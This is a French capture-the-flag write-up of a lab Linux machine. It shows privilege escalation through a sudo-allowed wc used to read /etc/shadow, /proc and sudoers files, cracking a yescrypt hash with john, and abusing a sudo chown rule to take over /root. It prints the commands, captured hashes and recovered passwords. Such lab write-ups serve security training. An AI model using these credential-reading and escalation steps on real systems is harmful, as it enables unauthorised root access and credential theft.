> ![Grandline #2](/screenshots/grandline_2/grandline_2.png)
# Challenge Grandline #2

**Difficulté :** Medium
**Objectif :** récupérer `root.txt`
**Point de départ :** accès SSH en tant que `zoro` (obtenu [via Grandline #1](/fuzz/grandline.md))

## Techniques utilisées

- Énumération locale (sudo, SUID, historique, processus)
- Exploitation de lecture de fichier via binaire sudo
  (`wc --files0-from`) - GTFOBins
- Lecture de fichiers système sensibles (`/etc/shadow`, `/proc/`,
  `/etc/sudoers.d/`)
- Cassage de hash (john, wordlist rockyou)
- Élévation de privilèges via `chown` sudo mal configuré
- Changement d'utilisateur local (`su`)

## Outils utilisés

- `sudo -l` - énumération des droits sudo
- `find` - recherche de binaires SUID
- `wc --files0-from` - lecture de fichiers arbitraires en tant que
  root (GTFOBins)
- `john` - cassage de hash yescrypt
- `su` - changement d'utilisateur local
- Boucle bash personnalisée - énumération des processus via `/proc/`

## Étapes réalisées

### 1. Énumération locale initiale

Vérification des droits sudo de l'utilisateur courant :

```
sudo -l
```

**Résultat :**
> ![Sudo -l](/screenshots/grandline_2/sudo_l_gl2.png)

```
User zoro may run the following commands on grandline:
    (root) NOPASSWD: /usr/bin/wc
```

→ `wc` peut être exécuté en tant que `root`, sans mot de passe. Pas
immédiatement évident comme vecteur d'exploitation à première vue.

Recherche de binaires SUID :

```
find / -perm -4000 2>/dev/null
```

- `-perm -4000` : filtre les fichiers dont le bit SUID est positionné.
- `2>/dev/null` : redirige les erreurs (accès refusés) vers `/dev/null`
  pour ne garder qu'une sortie lisible.

**Résultat :**
> ![Binaires SUID](/screenshots/grandline_2/binaire_suid.png)

```
/usr/bin/mount
/usr/bin/passwd
/usr/bin/umount
/usr/bin/chfn
/usr/bin/gpasswd
/usr/bin/newgrp
/usr/bin/su
/usr/bin/chsh
/usr/bin/sudo
/usr/lib/dbus-1.0/dbus-daemon-launch-helper
/usr/lib/openssh/ssh-keysign
```

→ Tous des binaires SUID standards sur Debian. Aucun binaire
inhabituel exploitable via cette piste.

Inspection du répertoire personnel et de l'historique :

```
ls -la ~
cat ~/.bash_history
```
**Résultat :**
> ![Ls -la](/screenshots/grandline_2/ls_la.png)

→ Aucun fichier intéressant, pas d'historique de commandes
disponible.


### 2. Exploitation de `wc` via GTFOBins

Recherche sur GTFOBins : `wc` est référencé pour une exploitation de type "File read" via sudo. La commande `wc --files0-from FICHIER` traite le contenu du fichier cible comme une liste de chemins séparés par des octets nuls (`\x00`). Si le contenu du fichier ne correspond pas à une liste de chemins valides, le message d'erreur produit par `wc` contient le contenu brut du fichier original c'est ce détournement qui permet la lecture arbitraire.

Validation de la technique sur `/etc/shadow` :

**`sudo wc --files0-from /etc/shadow`**

Cette commande cible le fichier `/etc/shadow`, un fichier système sensible qui centralise les mots de passe (sous forme de hash) de tous les utilisateurs du système. Par défaut, ses permissions (`-rw-r-----`, propriétaire `root`, groupe `shadow`) le rendent inaccessible en lecture à un utilisateur standard comme `zoro`.
La technique GTFOBins permet de contourner cette restriction, en détournant `wc` (autorisé via sudo) pour lire son contenu.


**Résultat :** 
> ![Sudo WC](/screenshots/grandline_2/sudo_wc.png)

Le contenu de `/etc/shadow` apparaît dans les messages
d'erreur, confirmant que la technique fonctionne. Données récupérées :

```
root:*:20689:0:99999:7:::
...
zoro:$y$j9T$mJLv1ALgE3jaPEVVEdHUf0$0eJDHLuGGQU1zAajFDnIgC2qQ75.kfg91SKjiABjPr2:20696:...
luffy:$y$j9T$/eQAkWW1lsj0UU4Nz/Wu30$Gj0pvuvZoAEGXQ/fD/aXgJ9w7JLsipiHJxnq6BkVNLC:20696:...
```
Le résultat est exploitable : il révèle les hashs de mots de passe des utilisateurs du système (dont celui de `luffy`).

### Identification du type de hash

Le hash récupéré depuis `/etc/shadow` se présente sous la forme
suivante :
```
y
yj9T
/eQAkWW1lsj0UU4Nz/Wu30
/eQAkWW1lsj0UU4Nz/Wu30Gj0pvuvZoAEGXQ/fD/aXgJ9w7JLsipiHJxnq6BkVNLC
```

Les hashs de mots de passe stockés dans `/etc/shadow` suivent un format standardisé : `$ID$SALT$HASH`, où le champ `$ID$` situé au début de la chaîne identifie l'algorithme de hachage utilisé.

Le préfixe `$y$` correspond à l'algorithme **yescrypt**, l'algorithme de hachage de mot de passe utilisé par défaut sur les distributions Linux récentes.

Cette identification du type de hash est une étape préalable nécessaire avant tout cassage, car elle conditionne l'outil et le mode d'attaque à utiliser (`john` prend en charge nativement le format yescrypt).

→ Hash yescrypt récupéré pour l'utilisateur `luffy`.


Validation que `/root/` est accessible en tant que root via cette
technique :

**`sudo wc --files0-from /root/.bashrc`**

Cette commande cible le fichier `.bashrc` situé dans le répertoire personnel de `root` (`/root/.bashrc`), un simple fichier de configuration bash, sans contenu sensible en lui-même. Comme l'intégralité du répertoire `/root/` appartient à `root` et n'est pas accessible à un utilisateur standard comme `zoro`, ce fichier ne pourrait normalement pas être lu directement.

Cibler ce fichier permet de vérifier que la technique de lecture fonctionne sur n'importe quel fichier appartenant à `root`, et pas seulement sur `/etc/shadow` qui bénéficie de permissions particulières. 
Cette validation donne un indice sur une possible recherche du flag aux emplacements sous `/root/`.

→ Contenu du `.bashrc` de `root` affiché → `/root/` existe bien et est
accessible via cette méthode de lecture.


### 3. Recherche exhaustive du fichier flag (échecs)

`wc` étant le seul binaire autorisé sans mot de passe via sudo, et cet outil ne permettant que de lire le contenu d'un fichier existant (pas de listage de répertoire), il n'était pas possible de simplement afficher le contenu de `/root/` pour repérer le nom exact du flag. 

Une série de chemins et de noms de fichiers potentiels donc été testée :
[Voir tests](/research/grandline/grandline_2/grandline_search_root_failed.md).

→ Aucune clé SSH présente pour `root`.

### 4. Exploration de `/proc/` pour trouver des indices

#### Identification des PID testés

Un PID (*Process ID*) est l'identifiant numérique attribué par le noyau Linux à chaque processus en cours d'exécution. Le dossier `/proc/<PID>/` donne accès à diverses informations sur ce processus précis, notamment ses variables d'environnement (`environ`) et sa ligne de commande (`cmdline`).

- **PID 1** correspond systématiquement au tout premier processus lancé au démarrage du système ou du conteneur (le processus "init"). Il ne nécessite aucune découverte préalable : sa présence est garantie sur toute machine Linux, ce qui en fait un point d'entrée naturel pour l'exploration de `/proc/`.

- **PID 18** correspond au processus de l'application Flask du challenge, identifié lors de l'énumération plus large des processus actifs (voir la boucle sur `/proc/<pid>/cmdline` en fin de section).

Variables d'environnement du processus init  (PID 1):

```
sudo wc --files0-from /proc/1/environ
```
**Résultat :** 
> ![Sudo WC](/screenshots/grandline_2/wc__proc.png)

→ Variables de contexte Docker (`CHALLENGE_ID=123`, `TEAM_ID=1260`, `USER_ID=2233`).

Variables d'environnement du processus Flask (PID 18) :

```
sudo wc --files0-from /proc/18/environ
```
**Résultat :** 
> ![Sudo WC](/screenshots/grandline_2/wc_proc_2.png)

→ Mêmes variables de contexte.

Ligne de commande du processus PID 1 :

```
sudo wc --files0-from /proc/1/cmdline
```
**Résultat :** 
> ![Sudo WC](/screenshots/grandline_2/wc_proc_3.png)

```
wc: bash: No such file or directory
5  8 68 /root/scripts/init.sh
```

→ PID 1 exécute `/root/scripts/init.sh` découverte d'un dossier `/root/scripts/` inconnu jusqu'ici.

Lecture de `/root/scripts/init.sh` :

```
sudo wc --files0-from /root/scripts/init.sh
```

**Résultat :** 
> ![Sudo WC](/screenshots/grandline_2/wc_proc_4.png)

```
#!/bin/bash
service ssh start
sleep 2
python3 /var/www/html/app.py
```

→ L'application Flask tourne depuis `/var/www/html/app.py`. 
Tests sur `/root/scripts/root.txt` et `/root/scripts/flag.txt` : infructueux.

Lecture du vrai `app.py` en production :

```
sudo wc --files0-from /var/www/html/app.py
```
**Résultat :** 
> ![Sudo App.py](/screenshots/grandline_2/sudo_app_py.png)

→ Code source complet révélé. Différences notables avec la version
Git de Grandline #1 :

- La vraie clé API `57db5c001c802fc4be25afb02cff9bf8` est présente.
- Un troisième utilisateur, `naruto`, est référencé (avec comme mot de passe `whatAmIDoingHere?`).
- La logique de vérification confirme ce qui avait été découvert dans Grandline #1.

Énumération des processus actifs via `/proc/<pid>/cmdline` :

```
for pid in $(ls /proc | grep -E '^[0-9]+$'); do
  result=$(sudo wc --files0-from /proc/$pid/cmdline 2>&1 | head -1)
  echo "PID $pid: $result"
done
```

**Résultat :** 
> ![Boucle For PID](/screenshots/grandline_2/for_pid.png)

- `ls /proc | grep -E '^[0-9]+$'` : liste uniquement les entrées numériques du dossier `/proc` (chaque processus actif possède un sous-dossier nommé d'après son PID).
- Pour chaque PID trouvé, la commande `sudo wc --files0-from/proc/$pid/cmdline` est exécutée pour révéler, via la même technique GTFOBins, la ligne de commande complète du processus correspondant.
- `head -1` : ne garde que la première ligne du résultat (suffisant ici pour identifier le programme lancé).


```
PID 1:  bash (/root/scripts/init.sh)
PID 16: sshd: /usr/sbin/sshd [listener]
PID 18: python3 (/var/www/html/app.py)
PID 33519: sshd-session: zoro [priv]
PID 33527: sshd-session: zoro@pts/0
PID 33528: -bash
```

→ Pas de processus suspect ou inconnu.

Lecture de `/proc/mounts` :

```
cat /proc/mounts
```
**Résultat :** 
> ![Cat](/screenshots/grandline_2/cat_proc.png)

→ Système de fichiers Docker overlay classique. Aucun montage externe inhabituel contenant un flag.

### 5. Découverte de la clé via `/etc/sudoers.d/`

Le fichier `/etc/sudoers` (et son répertoire complémentaire `/etc/sudoers.d/`) définit les règles précisant quels utilisateurs peuvent exécuter quelles commandes via `sudo`, avec ou sans mot de passe. Plutôt que de tout centraliser dans un seul fichier, `/etc/sudoers.d/` permet de déclarer ces règles dans des fichiers séparés, souvent un par utilisateur ou par service une pratique courante pour faciliter la gestion des permissions sur un système.

Chaque ligne de ces fichiers suit généralement la syntaxe :

Lecture des fichiers sudoers individuels :

```
sudo wc --files0-from /etc/sudoers.d/luffy
sudo wc --files0-from /etc/sudoers.d/zoro
```

**Résultat :** 
> ![Sudo WC](/screenshots/grandline_2/sudoers.png)

```
luffy ALL=(root) NOPASSWD: /bin/chown
zoro ALL=(root) NOPASSWD: /usr/bin/wc
```

→ **Découverte clé :** `luffy` peut exécuter `/bin/chown` en tant que `root`, sans mot de passe. `chown` permet de changer le propriétaire d'un fichier y compris des fichiers appartenant à `root`. C'est un vecteur d'élévation de privilèges classique, également référencé sur GTFOBins.

**Stratégie identifiée :** obtenir l'accès à `luffy` → exécuter `sudo chown luffy /root` → lister `/root/` → récupérer le flag.


### 6. Cassage du hash de `luffy`

Hash récupéré précédemment depuis `/etc/shadow` :

```
$y$j9T$/eQAkWW1lsj0UU4Nz/Wu30$Gj0pvuvZoAEGXQ/fD/aXgJ9w7JLsipiHJxnq6BkVNLC
```

Depuis le conteneur Exegol :

```
echo '$y$j9T$/eQAkWW1lsj0UU4Nz/Wu30$Gj0pvuvZoAEGXQ/fD/aXgJ9w7JLsipiHJxnq6BkVNLC' > /tmp/luffy.hash
john --wordlist=/usr/share/wordlists/rockyou.txt /tmp/luffy.hash
```

- `echo '...' > /tmp/luffy.hash` : enregistre le hash dans un fichier local, format attendu par `john`.
- `john --wordlist=/usr/share/wordlists/rockyou.txt /tmp/luffy.hash` :
  lance une attaque par dictionnaire sur ce hash, en testant chaque mot de la wordlist `rockyou.txt` (l'une des plus connues pour ce type d'attaque).

**Résultat :** 
> ![John](/screenshots/grandline_2/john.png)
```
onepiece         (?)
1g 0:00:00:07 DONE
```

→ Mot de passe de `luffy` : `onepiece`


### 7. Tentative de connexion SSH en `luffy` (échec)

```
ssh luffy@IP
```
**Résultat :** 
> ![Ssh Luffy](/screenshots/grandline_2/ssh_luffy.png)

→ `Permission denied` SSH est restreint pour le compte `luffy` côté serveur (probablement via une directive `AllowUsers` ou `DenyUsers` dans `/etc/ssh/sshd_config`).

### 8. Changement d'utilisateur via `su` depuis le shell `zoro`

```
su luffy
```
**Résultat :** 
> ![Su Luffy](/screenshots/grandline_2/su_luffy.png)

- `su luffy` : change l'utilisateur courant vers `luffy`, en demandant son mot de passe local (contrairement à SSH, cette méthode n'est pas soumise aux restrictions de connexion à distance).

Mot de passe : `onepiece` → succès. Shell obtenu en tant que `luffy@grandline`.

### 9. Exploitation de `chown` pour découvrir & lire le flag

Changement du propriétaire de `/root/` pour en lister le contenu :

```
sudo chown luffy /root
ls /root
```

- `sudo chown luffy /root` : autorisé sans mot de passe pour `luffy` (règle sudo découverte à l'étape 5), cette commande change le propriétaire du répertoire `/root` vers `luffy`, ce qui permet ensuite d'en lister le contenu normalement.

**Résultat :** 
> ![Su Luffy](/screenshots/grandline_2/ls_luffy.png)

```
ThisIsATre4sureDidYouExpectRootDotTXT.txt  scripts
```

Changement du propriétaire du fichier flag et lecture :

```
sudo chown luffy /root/ThisIsATre4sureDidYouExpectRootDotTXT.txt
cat /root/ThisIsATre4sureDidYouExpectRootDotTXT.txt
```

**Résultat :**
> ![Sudo chown](/screenshots/grandline_2/sudo_chown.png)

```
{EPI-masked-flag}
```

## Conclusion

L'accès `root` (via la lecture du flag) a été obtenu par enchaînement de deux failles distinctes : une lecture de fichier arbitraire via `sudo wc --files0-from` (GTFOBins) ayant permis de récupérer le hash de `luffy` et de découvrir une règle `sudo` mal configurée (`/bin/chown` sans mot de passe), puis l'abus de cette règle `chown` pour s'approprier `/root/` et son contenu, une fois authentifié en tant que `luffy` via `su`.